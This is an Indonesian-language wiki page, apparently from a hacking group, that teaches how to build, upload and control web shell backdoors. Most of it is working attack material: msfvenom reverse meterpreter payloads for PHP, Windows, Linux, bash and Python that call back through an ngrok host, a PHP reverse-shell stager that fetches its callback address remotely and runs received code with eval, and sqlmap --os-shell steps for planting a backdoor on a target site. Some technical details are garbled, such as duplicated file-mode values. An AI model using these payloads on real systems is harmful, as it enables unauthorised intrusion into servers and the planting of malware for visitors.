## [?] Pembahasan Web Shell Backdoor
Selamat Datang Di wiki By Indo Security! Lihat Dokumentasi Di Bawah ini Mengenai Penjelasan Detail 
Tentang Web Shell Backdoor Dan Cara Menggunakan Nya Dan Berbagai Informasi Lain Nya

**Backdoor adalah perangkat lunak yang digunakan untuk mengakses sistem, aplikasi, atau jaringan tanpa harus menangani proses autentikasi**
**Backdoor disisipkan ke dalam kode sistem maupun sebuah program secara diam-diam sehingga pengguna tidak mengetahui ada backdoor pada sistemnya**

***
## [?] Berikut Beberapa List Pembahasan Web Shell Backdoor :
* [Materi Cara Membuat Shell Backdoor Tanpa Recorde](https://github.com/rupatindo/Documents/wiki/WEB-shell-Backdoor#x-materi-cara-membuat-backdoor-tanpa-recorde-)
* [Cara Upload Shell Backdoor Ke Server Menggunakan Sqlmap](https://github.com/rupatindo/Documents/wiki/WEB-shell-Backdoor#-cara-upload-shell-menggunakan-sqlmap-)
* [Cara Remote IP Dan Port Shell Backdoor PHP](https://github.com/rupatindo/Documents/wiki/WEB-shell-Backdoor#-cara-remote-ip-dan-port-shell-backdoor-php)

***
## [?] Permission Pada File/Folder
Berikut Pembahasan Permission Pada File/Folder Command Line Di Sistem Linux/Unix
Ada Tiga Jenis Pengguna Yang Memiliki Akses Pada File Ini Yaitu :

* `owner` Adalah Pengguna yang membuat dan memiliki file / direktori.
* `others` AdalahSemua pengguna lainnya dalam sistem yang bukan owner atau member dari sebuah grup.
* `group` Adalah Semua pengguna yang merupakan anggota dalam grup yang sama.
***
### [#] Berikut Simbol huruf yang mungkin akan sering Anda lihat :
Seperti Berikut  : `r, w, x, d`
* `D` Artinya Adalah Simbol Perizinana Untuk Tipe File Jenis Directori(Folder) Huruf `D` Biasa Nya berada di urutan pertama Jika File Tidak Terdekteksi Sebagai Directori(Folder) Maka Diawal Urutan Akan Diwakili Oleh Simbol `-` Yang Artinya `Tidak` Atau Bukan Folder
* Huruf `x` Adalah Permission Untuk Mengeksekusi File/Folder Dan kita sering Menggunakan Huruf ini untuk masuk ke Dalam Folder e.g `chmod +x data.txt` 
* Huruf `w` artinya Adalah Simbol Perizinan untuk menulis file folder Edit Dan Hapus.
* huruf `r` artinya adalah Simbol Perizinan Untuk read
***
### [#] Beberapa Mode Penting Yang Akan Berguna Untuk Permision : 
1. Mode: `0xC000` Ini mengidentifikasi mode file: `Socket`
2. Mode: `0xA000` Ini mengidentifikasi mode file: `Symbolic Link`
3. Mode: `0x8000` Ini mengidentifikasi mode file: `Regular`
4. Mode: `0x6000` Ini mengidentifikasi mode file: `Block special`
5. Mode: `0x8000` Ini mengidentifikasi mode file: `Directory`
6. Mode: `0x2000` Ini mengidentifikasi mode file: `Character special`
7. Mode: `0x1000` Ini mengidentifikasi mode file: `FIFO pipe`
***
### [?] Berikut ini adalah list yang paling sering digunakan untuk file:
* `-rw——-` `600` Maksud Nya Adalah Pemilik bisa membaca dan menulis.
* `-rw-r–r–` `644` Ini Adalah Pemilik bisa membaca dan menulis, group dan orang lain bisa membaca.
* `-rw-rw-rw-` `666` Adalah Pemilik, kelompok dan others bisa membaca dan menulis.
* `-rwx——` `700` Pemilik bisa membaca, menulis dan mengeksekusi, group dan yang lainnya tidak bisa melakukan apapun dengan file tersebut.
* `-rwx–x–x` `711` Pemilik bisa membaca, menulis dan mengeksekusi, kelompok dan orang lain bisa mengeksekusi.
* `-rwxr-xr-x` `755` Pemilik bisa membaca, menulis dan mengeksekusi, kelompok dan orang lain bisa membaca dan mengeksekusi.
* `-rwxrwxrwx` `777` Pemilik, kelompok dan orang lain bisa membaca, menulis dan melaksanakan.

[?] **Permission yang umum digunakan untuk direktori :**

* `drwx——` `700` Hanya pemilik yang bisa membaca dan menulis di direktori ini.
* `drwxr-xr-x` `755` Pemilik, kelompok dan lain-lain bisa membaca direktori, tapi pemiliknya hanya bisa mengubah isinya.

***
## [?] Seberapa Bahaya Nya Backdoor
Dengan memasang backdoor pada server, seorang hacker bisa Memasukan malware ke pengunjung website. Malware yang biasa Dimasukkan adalah Ransomware atau Adware Dimana Hacker bisa Mendapat keuntungan. Kalau website Anda terkena serangan ini, website Anda akan diblock langsung oleh browser seperti Chrome dan Opera.
* Hati-hati dengan email yang Anda terima hacker bisa saja Mengirim Virus Untuk Mendapatkan Hak Akses Leptop Anda
* Gunakan software anti-virus. Pastikan bahwa anti-virus Anda sudah terupdate ke versi terbaru Saat Ini 
* Hati-hati dengan software open-source pastikan bahwa software yang Anda gunakan mendapat rating bagus Dan Aman 

***
## [x] Materi Cara Membuat Backdoor Tanpa Recorde : 
* `getcwd()` Fungsi Ini Berguna Untuk Menampilkan Directori Yang Sedang Digunakan Saat Ini `/opt/lampp/htdocs/dashboard/shellbackdoor.1.0/` 
* `str_replace` adalah fungsi php yang digunakan untuk mengubah isi teks, karakter atau string. X adalah kata atau karakter yang akan diganti `$Directori = str_replace("\\","/", $Directori);`
* `explode()` adalah sebuah fungsi PHP yang berguna untuk mengubah suatu text atau kalimat yang terdiri dari kata-kata menjadi sebuah array berdasarkan separator atau tanda pemisah pada kalimat tersebut `$Directoris = explode("/", $Directori);`
* `opendir()` Adalah Fungsi Php yang berguna untuk membuka Direktori `opendir($Directori);`
* `readdir()` Adalah sebuah Fungsi Php yang berguna untuk Baca entri dari direktori `readdir($Directori);`
* `closedir()` Kegunaan Fungsi Ini adalah untuk menutup pembukaan direktori `closedir($Directori);`
*  `move_uploaded_file` adalah fungsi paling utama dalam script upload kita Form yang kita gunakan dalam proses Upload file tidak sama dengan Form yang kita gunakan hanya untuk mengirim Text, akan tetapi kita harus menambahkan fungsi `enctype="multipart/form-data"` supaya file dapat dikenali
* Pada bagian script PHP, kita bisa melihat beberapa fungsi `$_FILES` yang bisa kita gunakan dalam proses Upload file, diantaranya : `$_FILES['file']['type']` => Fungsi ini digunakan untuk mengetahui jenis file yang di upload
`$_FILES['file']['name']` => Fungsi ini digunakan untuk mengetahui nama file yang di upload `$_FILES['file']['size']` => Fungsi ini digunakan untuk mengetahui ukuran file yang di upload
* `filesize` adalah Fungsi Php Untuk Menampilkan Ukuran Size Pada File `filesize($isiDirectori);`
* `round()` adalah fungsi pembulatan yang menghasilkan bilangan bulat terdekat dari bilangan aslinya. Pada round() angka 0.5 ke atas akan dibulatkan ke atas dan 0.49 akan dibulatkan ke bawah
* `fwrite()` digunakan untuk menyimpan data file dalam bentuk kesatuan blok. Misal digunakan untuk menyimpan data bertipe float atau data bertipe struct. `fwrite(test.txt);`
* `rmdir()` digunakan untuk menghapus direktori kosong pada Linux. rmdir merupakan command. [option] merupakan modifier opsional yang mengubah cara kerja command. DirectoryName merupakan direktori yang hendak dihapus `rmdir(test.txt)`


***
## [x] Shell Backdoor For Metasploit
* Backdoor Di Metasploit Mengacu Pada Modul Exploit. Ada Tiga Jenis Modul Payload Dalam Metasploit Framework: Singles, Stagers, dan Stages. Jenis-jenis yang berbeda ini memungkinkan untuk banyak fleksibilitas dan dapat berguna di berbagai jenis skenario

* Membuat Shell Backdoor Menggunakan AntarMuka Garis Printah Msfvenom MSFvenom adalah kombinasi dari Msfpayload dan Msfencode, menempatkan kedua alat ini ke dalam instance Framework tunggal. msfvenom menggantikan msfpayload dan msfencode pada 8 Juni 2015.

***
### [>] Shell Backdoor Metasploit For Ngrok
Ngrok adalah proxy server untuk membuat / membuka jaringan private melalui NAT atau firewall untuk menghubungkan localhost ke internet dengan tunnel yang aman.
Jika Sudah Seperti Dibawah Kita Bisa Memasukan IP publick Untuk Web Shell Nya

```
ngrok by @Byindosecurity

Session Status                online                                                                           
Account                       @gmail.com (Plan: Free)                                 
Version                       6.2.1                                                                 
Region                        United States (us)                                         
Web Interface                 http://127.2.2.1:0391                                                                           
Forwarding                    tcp://tcp.ngrok.io:15128 -> localhost:22                           
                                                                                            
Connections                   ttl     opn     rt1     rt5     p50     p90                   
                              0        0       0.0     0.00     00.0    0.00 

```
***
### [>] Shell Backdoor Metasploit For Website
```
create Web Shell
* msfvenom -p php/meterpreter/reverse_tcp LHOST=0.tcp.ngrok.io LPORT=[PORT] -f raw > Webshell.php

Use Web Shell
* use exploit/multi/handler
* set payload php/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [>] Shell Backdoor Metasploit For Windows
```
create Web Shell
* msfvenom -p windows/meterpreter/reverse_tcp LHOST=0.tcp.ngrok.io LPORT=[PORT] -f exe > Webshell.exe

Use Web Shell
* use exploit/multi/handler
* set payload windows/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [>] Shell Backdoor Metasploit For Linux
```
create Web Shell
* msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=0.tcp.ngrok.io LPORT=[PORT] -f elf > Webshell.elf

Use Web Shell
* use exploit/multi/handler
* set payload linux/x86/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [>] Shell Backdoor Metasploit For Bash
```
create Web Shell
* msfvenom -p  cmd/unix/reverse_bash LHOST=0.tcp.ngrok.io LPORT=[PORT] -f raw > shell.sh

Use Web Shell
* use exploit/multi/handler
* set payload cmd/unix/reverse_bash
* set lhost 127.0.0.1
* set lport 22
* exploit
```
### [>] Shell Backdoor Metasploit For Python
```
create Web Shell
* msfvenom -p python/meterpreter/reverse_tcp lhost=0.tcp.ngrok.io lport=15527 -f raw -o Webshell.py

Use Web Shell
* use exploit/multi/handler
* set payload python/meterpreter/reverse_tcp
* set lhost 127.0.0.1
* set lport 22
* exploit
```
***
### [<] Cara Remote IP Dan Port Shell Backdoor PHP
> * $ip = file_get_contents ("Web-Server"); && $port = file_get_contents ("Web-Server");

Dan Diweb-Server Nya Silahkan Kalian Bikin File Seperti Ini :

> * host.txt (e.g "0.tcp.ngrok.io") && port.txt (e.g "13337")

### [<] Berikut Contoh Source Code Shell PHP :
***
```
Generate Shell Metasploit

/*<?php /**/ error_reporting(0); 
	$ip = file_get_contents("https://<yourdomain>/host.txt"); 
	$port = file_get_contents("https://<yourdomain>/port.txt"); 
	if (($f = 'stream_socket_client') && is_callable($f)) { 
		$s = $f("tcp://{$ip}:{$port}"); $s_type = 'stream'; 
	} if (!$s && ($f = 'fsockopen') && is_callable($f)) { 
		$s = $f($ip, $port); $s_type = 'stream'; 
	} if (!$s && ($f = 'socket_create') && is_callable($f)) { 
		$s = $f(AF_INET, SOCK_STREAM, SOL_TCP); $res = @socket_connect($s, $ip, $port); if (!$res) { 
			die(); } $s_type = 'socket'; 
		} if (!$s_type) { die('no socket funcs'); 
	} if (!$s) { 
		die('no socket'); 
	} switch ($s_type) { 
		case 'stream': $len = fread($s, 4); break; case 'socket': $len = socket_read($s, 4); break; 
	} if (!$len) { 
		die(); 
	} $a = unpack("Nlen", $len); $len = $a['len']; $b = ''; while (strlen($b) < $len) { 
		switch ($s_type) { 
			case 'stream': $b .= fread($s, $len-strlen($b)); break; case 'socket': $b .= socket_read($s, $len-strlen($b)); break; 
		} } $GLOBALS['msgsock'] = $s; $GLOBALS['msgsock_type'] = $s_type; if (extension_loaded('suhosin') && ini_get('suhosin.executor.disable_eval')) { 
			$suhosin_bypass=create_function('', $b); $suhosin_bypass(); 
		} else { 
			eval($b); 
		} die();
```
***
### [<] Cara Upload Shell Menggunakan SQLMAP :
* Check User `sqlmap -u http://DomainTarget/index.php?id=1 --current-user --is-dba` Jika current user is `DBA:    False` Maka Ada Problem `[07:26:50] [WARNING] potential permission problems detected ('command denied')` Harus Nya current user is `DBA: True`
* Tambahkan --os-shell pada akhir command SQLMap 
`sqlmap -u http://DomainTarget.com/index.php?id=21 -D Database --os-shell`
SQLMap akan memberi kita pilihan, bahasa apa yang disupport oleh web server tersebut. 
Silahkan Kalian Pilih Sesuai Bahasa Pemrograman Web server Target .
* `[INFO] the file stager has been successfully uploaded on 'C:/xampp/htdocs/' - http://DomainTarget.com:80/shell.php` SQLMap sukses mengupload backdoor. Sekarang kita buka file yang telah diupload.

## [x] Generate Shell Metasploit
```
Metasploit Listeners

1.   android/meterpreter/reverse_tcp
2.   cmd/windows/reverse_powershell
3.   java/jsp_shell_reverse_tcp
4.   linux/x64/meterpreter_reverse_https
5.   linux/x64/meterpreter_reverse_tcp
6.   linux/x64/shell/reverse_tcp
7.   osx/x64/meterpreter_reverse_https
8.   osx/x64/meterpreter_reverse_tcp
9.   php/meterpreter/reverse_tcp
10.  python/meterpreter_reverse_https
11.  python/meterpreter_reverse_tcp
12.  windows/x64/meterpreter_reverse_https
13.  windows/x64/meterpreter_reverse_tcp
14.  Previous menu
```








